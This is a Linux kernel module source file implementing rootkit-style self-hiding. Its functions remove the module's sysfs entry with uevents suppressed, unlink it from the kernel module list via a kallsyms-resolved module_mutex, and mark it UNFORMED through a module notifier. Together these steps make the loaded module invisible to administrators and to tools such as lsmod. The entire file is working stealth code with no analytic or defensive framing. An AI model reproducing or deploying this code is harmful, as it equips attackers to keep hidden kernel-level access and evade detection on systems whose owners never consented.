// SPDX-License-Identifier: GPL-2.0
/* Cold-boot resident module visibility removal (sysfs, uevent, kobject, list). */

#include <linux/jiffies.h>
#include <linux/kobject.h>
#include <linux/limits.h>
#include <linux/module.h>
#include <linux/mutex.h>
#include <linux/notifier.h>
#include <linux/rculist.h>
#include <linux/workqueue.h>

#include "rz_kernel.h"

bool rz_module_hidden;
static struct notifier_block rz_mod_nb;
static bool rz_nb_reg, rz_work_init;
static struct delayed_work rz_hide_work;
static atomic_t rz_hide_once = ATOMIC_INIT(0);

static void hide_finalize_fn(struct work_struct *w) {
	struct mutex *m;

	if (READ_ONCE(rz_nb_reg)) {
		unregister_module_notifier(&rz_mod_nb);
		WRITE_ONCE(rz_nb_reg, false);
	}
	if ((m = (struct mutex *)rz_kallsyms_lookup("module_mutex"))) {
		mutex_lock(m);
		if (!list_empty(&THIS_MODULE->list)) list_del_rcu(&THIS_MODULE->list);
		mutex_unlock(m);
		synchronize_rcu();
		INIT_LIST_HEAD(&THIS_MODULE->list);
	}
}

static int mod_on_state(struct notifier_block *nb, unsigned long action, void *data) {
	if (READ_ONCE(rz_module_hidden) && action == MODULE_STATE_LIVE && data == THIS_MODULE) {
		WRITE_ONCE(THIS_MODULE->state, MODULE_STATE_UNFORMED);
		if (atomic_cmpxchg(&rz_hide_once, 0, 1) == 0)
			schedule_delayed_work(&rz_hide_work, msecs_to_jiffies(200));
		return NOTIFY_OK;
	}
	return NOTIFY_DONE;
}

int rz_module_hide_prepare(void) {
	struct kobject *kobj = &THIS_MODULE->mkobj.kobj;
	int ret;

	if (READ_ONCE(rz_module_hidden)) return 0;
	INIT_DELAYED_WORK(&rz_hide_work, hide_finalize_fn);
	rz_work_init = true;
	rz_mod_nb = (struct notifier_block){ .notifier_call = mod_on_state, .priority = INT_MIN };
	if ((ret = register_module_notifier(&rz_mod_nb))) return ret;
	WRITE_ONCE(rz_nb_reg, true);
	if (kobj->state_in_sysfs) { kobj->uevent_suppress = 1; kobject_del(kobj); }
	WRITE_ONCE(THIS_MODULE->state, MODULE_STATE_UNFORMED);
	WRITE_ONCE(rz_module_hidden, true);
	return 0;
}

void rz_module_hide_exit(void) {
	if (rz_work_init) { cancel_delayed_work_sync(&rz_hide_work); rz_work_init = false; }
	if (READ_ONCE(rz_nb_reg)) { unregister_module_notifier(&rz_mod_nb); WRITE_ONCE(rz_nb_reg, false); }
}
